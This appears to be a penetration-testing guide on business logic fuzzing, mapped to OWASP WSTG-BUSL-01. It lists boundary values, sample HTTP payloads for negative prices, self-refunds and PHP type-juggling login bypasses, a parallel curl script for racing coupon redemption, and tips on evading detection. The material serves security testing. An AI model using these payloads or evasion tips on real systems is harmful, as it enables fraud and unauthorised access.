# Business Logic Fuzzing

> **OWASP Mapping:** WSTG-BUSL-01 — Test Business Logic Data Validation
> **OWASP Top 10:** A04:2021 Insecure Design
> **CWE:** CWE-20 (Improper Input Validation)
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

Business logic fuzzing differs fundamentally from traditional injection fuzzing. There are no universal "attack payloads" because vulnerabilities are specific to the application's business rules. A negative quantity is not inherently malicious -- it is only a vulnerability if the application fails to handle it correctly, resulting in price reversals, inventory manipulation, or unauthorized actions.

Standard vulnerability scanners miss business logic flaws because they test for known signatures (SQL syntax errors, XSS reflections). Business logic fuzzing requires understanding the application's intended behavior and then systematically testing inputs that violate assumptions developers made about valid data.

The approach is methodical: identify every input field, understand its expected constraints, then test values at and beyond every boundary. This process is slower than automated scanning but finds vulnerabilities that no scanner can detect.

---

## Technical Deep-Dive

### Boundary Value Fuzzing Methodology

Every input has expected boundaries. Bugs cluster at the edges of those boundaries. Systematically test each boundary:

#### Numeric Boundaries

```
Test value          | Rationale
--------------------|------------------------------------------
0                   | Zero often triggers division errors or bypasses
-1                  | Negative values may reverse logic
1                   | Minimum valid positive value
min - 1             | Just below valid range
min                 | Exact minimum boundary
min + 1             | Just above minimum
max - 1             | Just below maximum
max                 | Exact maximum boundary
max + 1             | Just above valid range
2147483647          | MAX_INT (32-bit signed): 2^31 - 1
2147483648          | MAX_INT + 1: integer overflow
4294967295          | MAX_UINT (32-bit unsigned): 2^32 - 1
4294967296          | MAX_UINT + 1
9999999999999       | Very large number (exceeds typical DB column)
-2147483648         | MIN_INT (32-bit signed)
-2147483649         | MIN_INT - 1: underflow
0.1                 | Fractional where integer expected
1e308               | Near float max
NaN                 | Not a number
Infinity            | Positive infinity
-Infinity           | Negative infinity
```

**Example: Quantity field in a shopping cart**

```http
POST /api/cart/update HTTP/1.1
Content-Type: application/json

{"item_id": 42, "quantity": FUZZ}
```

Test values: `0`, `-1`, `-100`, `0.5`, `0.001`, `99999999`, `2147483647`, `2147483648`, `NaN`, `Infinity`, `1e10`, `"abc"`, `null`, `true`, `[]`, `{}`

#### String Boundaries

```
Test value                | Rationale
--------------------------|------------------------------------------
""                        | Empty string
" "                       | Single space
"a"                       | Single character
"a" * max_length          | Exact maximum length
"a" * (max_length + 1)    | One beyond maximum
"a" * 10000               | Very long string (buffer issues)
"a" * 100000              | Extremely long (memory/DoS)
"\t\n\r"                  | Whitespace characters only
"\x00"                    | Null byte
"admin\x00extra"          | Null byte injection
"\u200B"                  | Zero-width space (invisible char)
"a\nb"                    | Newline injection
```

#### Array Boundaries

```json
// Empty array
{"tags": []}

// Single element
{"tags": ["value"]}

// Maximum elements (if known, e.g., 10)
{"tags": ["a","b","c","d","e","f","g","h","i","j"]}

// Maximum + 1
{"tags": ["a","b","c","d","e","f","g","h","i","j","k"]}

// Very large array
{"tags": ["a","b","c","d", ... /* 10000 elements */ ]}

// Nested arrays
{"tags": [["nested"]]}

// Mixed types
{"tags": ["string", 123, null, true, {"key": "val"}]}
```

#### Date and Time Boundaries

```
Test value                | Rationale
--------------------------|------------------------------------------
1970-01-01T00:00:00Z      | Unix epoch
0000-01-01                | Minimum date
9999-12-31                | Maximum date
2000-02-29                | Leap year valid
2001-02-29                | Non-leap year invalid
2038-01-19T03:14:07Z      | 32-bit Unix timestamp overflow
2038-01-19T03:14:08Z      | Just past Y2038
1969-12-31T23:59:59Z      | One second before epoch (negative timestamp)
2025-13-01                | Invalid month
2025-02-30                | Invalid day
""                        | Empty date
"not-a-date"              | Non-date string
"2025-01-01 25:00:00"     | Invalid hour
timezone boundaries       | UTC vs local time edge cases
```

### Integer Overflow and Underflow in Web Contexts

Web applications process numeric inputs in various backend languages, each with different integer handling:

#### Quantity Field Attacks

```http
# Negative quantity to reverse charges
POST /api/cart/add HTTP/1.1
Content-Type: application/json

{"product_id": 1, "quantity": -5, "price": 29.99}
# If backend calculates: total = quantity * price = -149.95
# This might credit the user's account

# Zero quantity to bypass minimum order
{"product_id": 1, "quantity": 0}

# Integer overflow: 2^31 might wrap to negative
{"product_id": 1, "quantity": 2147483648}
```

#### Price and Amount Field Attacks

```http
# Fractional cent amounts
POST /api/payment HTTP/1.1
Content-Type: application/json

{"amount": 0.001}
# Rounding errors: $0.001 might round to $0.00 but still process

# Negative amount (refund to self)
{"amount": -100.00}

# Very large amount (overflow)
{"amount": 99999999999.99}

# Scientific notation
{"amount": 1e-10}
{"amount": 1e308}
```

#### Pagination Attacks

```http
# Negative offset (may dump data or cause errors)
GET /api/users?offset=-1&limit=10 HTTP/1.1

# Very large limit (extract all records)
GET /api/users?offset=0&limit=999999 HTTP/1.1

# Zero page
GET /api/users?page=0 HTTP/1.1

# Overflow page number
GET /api/users?page=2147483648 HTTP/1.1

# Negative limit
GET /api/users?offset=0&limit=-1 HTTP/1.1
```

### Type Juggling and Confusion Fuzzing

Web applications may handle unexpected types differently than expected, especially in loosely-typed languages (PHP, JavaScript):

#### Type Confusion Test Matrix

```http
# String where integer expected
{"quantity": "abc"}
{"quantity": "1abc"}          # Partial parse: PHP intval("1abc") = 1
{"quantity": "0x1A"}          # Hex notation
{"quantity": "010"}           # Octal notation (PHP: 8)
{"quantity": "1.0e2"}         # Scientific notation (100)

# Array where string expected
{"username": ["admin"]}
{"username": {"key": "value"}}

# Boolean where string expected
{"username": true}             # PHP: true == "admin" is false, true == 1 is true
{"username": false}
{"password": true}             # In PHP loose comparison: true == "any_string" is true

# Null values
{"username": null}
{"quantity": null}

# Multiple types in same request
{"id": "1"}                    # String "1"
{"id": 1}                      # Integer 1
{"id": 1.0}                    # Float 1.0
{"id": true}                   # Boolean true
{"id": [1]}                    # Array [1]
{"id": {"value": 1}}           # Object
```

#### PHP Type Juggling Specifics

PHP loose comparisons (`==`) are notorious for type juggling vulnerabilities:

```php
// These are all TRUE in PHP with ==
0 == "any_string"       // true (PHP < 8.0)
"0e12345" == "0e67890"  // true (both parse as 0 in scientific notation)
"0" == false            // true
"" == null              // true
"1" == true             // true
```

Test authentication bypasses:
```http
# Magic hash: if password hash starts with 0e, it equals 0
{"username": "admin", "password": 0}
{"username": "admin", "password": "0"}
{"username": "admin", "password": true}
{"username": "admin", "password": []}
```

### Floating Point Precision Fuzzing

IEEE 754 floating point representation causes precision issues that affect currency calculations:

```python
# Classic floating point issue
0.1 + 0.2 = 0.30000000000000004  # not 0.3

# Currency rounding attack examples
99.999 -> if rounded down to 99.99, user pays less
100.001 -> if rounded down to 100.00, boundary bypass
0.004 * 3 = 0.012 -> rounds to 0.01
0.005 -> banker's rounding may go either way
```

**Practical test: discount boundary bypass**

```http
# If 10% discount applies at $100+, test boundary
POST /api/cart/checkout HTTP/1.1
Content-Type: application/json

{"total": 99.999}      # Does it get the $100+ discount?
{"total": 100.001}     # Verify discount applies
{"total": 99.995}      # Rounding to 100.00?
```

### State Parameter Fuzzing

Applications that encode workflow state in parameters are vulnerable to state manipulation:

```http
# Order status manipulation
POST /api/order/update HTTP/1.1
{"order_id": 1234, "status": "shipped"}    # Skip payment step
{"order_id": 1234, "status": "refunded"}   # Self-refund
{"order_id": 1234, "status": "completed"}  # Skip verification

# Step ID manipulation in multi-step workflows
POST /api/registration/step HTTP/1.1
{"step": 5, "data": {...}}                 # Skip steps 1-4 (validation)
{"step": 0}                                # Invalid step
{"step": -1}                               # Negative step
{"step": 999}                              # Far beyond final step

# HMAC-protected state: if you can identify the HMAC key or algorithm
# Test with modified state and recalculated HMAC
# Test with removed HMAC (does the app check?)
# Test with empty HMAC value
{"state": "modified_data", "hmac": ""}
{"state": "modified_data"}                 # HMAC field removed entirely
```

### Concurrent Request Fuzzing (Race Conditions)

Race conditions in business logic occur when multiple requests process simultaneously:

```bash
# Send 20 simultaneous requests to redeem a single-use coupon
seq 1 20 | xargs -P 20 -I {} curl -s -o /dev/null -w "%{http_code}\n" \
  -X POST http://target.com/api/coupon/redeem \
  -H "Content-Type: application/json" \
  -H "Cookie: session=TOKEN" \
  -d '{"coupon_code": "SAVE50"}'

# Using Turbo Intruder (Burp extension) for precise timing
# Script sends all requests in a single TCP connection burst
# This is far more effective than parallel curl
```

**Common race condition targets:**
- Coupon/voucher redemption (use once, apply many times)
- Account balance transfers (transfer more than available)
- Vote/like systems (vote multiple times)
- Inventory purchase (buy last item twice)
- Gift card activation (activate same card from two sessions)
- File upload + processing (upload then replace before processing)

### Encoding Variation Fuzzing

Business-critical fields may be vulnerable to encoding-based bypasses:

```http
# Unicode normalization attacks
{"username": "admin"}           # Normal
{"username": "\u0061dmin"}      # Unicode escape for 'a'
{"username": "adm\u0131n"}     # Turkish dotless i (U+0131)
{"username": "a]dmin"}         # Homoglyph

# Double encoding
{"path": "%252e%252e%252f"}    # Double-encoded ../

# Mixed case where case-insensitive comparison happens
{"role": "ADMIN"}
{"role": "Admin"}
{"role": "aDmIn"}
```

### Burp Suite for Business Logic Fuzzing

**Repeater for manual boundary testing:**
1. Capture a legitimate request in Proxy
2. Send to Repeater (Ctrl+R)
3. Modify one field at a time with boundary values
4. Compare response to baseline (use Comparer: Ctrl+click two responses)

**Intruder for systematic ranges:**
1. Send request to Intruder (Ctrl+I)
2. Mark the target field as payload position
3. Payload type "Numbers": set range (e.g., -100 to 100, step 1)
4. Payload type "Simple list": paste boundary values
5. Configure Grep-Match for error indicators
6. Sort results by status code, length, or grep match

### Business Logic Fuzzing Matrix

Use this checklist for every input field encountered:

```
FIELD TYPE          | TEST VALUES
--------------------|----------------------------------------------------
Quantity/Count      | 0, -1, -MAX, 0.5, MAX_INT, MAX_INT+1, NaN, Inf
Price/Currency      | 0, -1, 0.001, 0.009, 99999999, scientific notation
Percentage          | -1, 0, 100, 101, 999, 0.001
Email               | empty, no @, multiple @, very long local part
Phone               | empty, letters, too short, too long, country codes
Date                | epoch, far past, far future, invalid format, leap day
Age/Year            | 0, -1, 150, 999, current year+1
Username            | empty, spaces, special chars, very long, null bytes
File size           | 0 bytes, 1 byte, max+1, very large
Enum/Select         | out-of-range value, empty, value from different enum
Boolean             | 2, -1, "true", "yes", "1", null, empty string
ID/Reference        | 0, -1, other user's ID, non-existent ID, MAX_INT
Color/Hex           | invalid hex, too short, too long, special chars
URL                 | empty, javascript:, data:, file://, very long
Coordinates         | lat>90, lng>180, negative, 0/0, extreme precision
```

---

## Detection & Mitigation Awareness

Business logic fuzzing is inherently difficult to detect because:

- Individual requests look legitimate (no SQL syntax, no script tags)
- Values are within normal character sets
- Request patterns may not be sequential or high-volume

**Detection indicators:**
- Unusual values in application logs (negative quantities, extreme amounts)
- Failed validation events clustered from a single session
- Multiple identical requests within milliseconds (race condition testing)
- Systematic boundary value patterns in a single session

**Evasion considerations:**
- Space tests across multiple sessions
- Use realistic-looking values (do not test -999999 if real users never enter negatives)
- Test race conditions during peak usage hours to blend with legitimate traffic
- Keep total request volume low; quality over quantity

---

## Cross-References

- [Logic Flaw Methodology](../10-business-logic/logic-flaw-methodology.md) -- Systematic approach to finding business logic vulnerabilities
- [Payment Manipulation](../10-business-logic/payment-manipulation.md) -- Price and payment-specific business logic attacks

---

## References

- OWASP WSTG-BUSL-01: https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/10-Business_Logic_Testing/01-Test_Business_Logic_Data_Validation
- OWASP Testing for Business Logic: https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/10-Business_Logic_Testing/
- CWE-20 Improper Input Validation: https://cwe.mitre.org/data/definitions/20.html
- IEEE 754 Floating Point: https://en.wikipedia.org/wiki/IEEE_754
- PHP Type Juggling: https://www.php.net/manual/en/types.comparisons.php
- Turbo Intruder: https://portswigger.net/bappstore/9abfe09175994f2ca02f3694584d205d
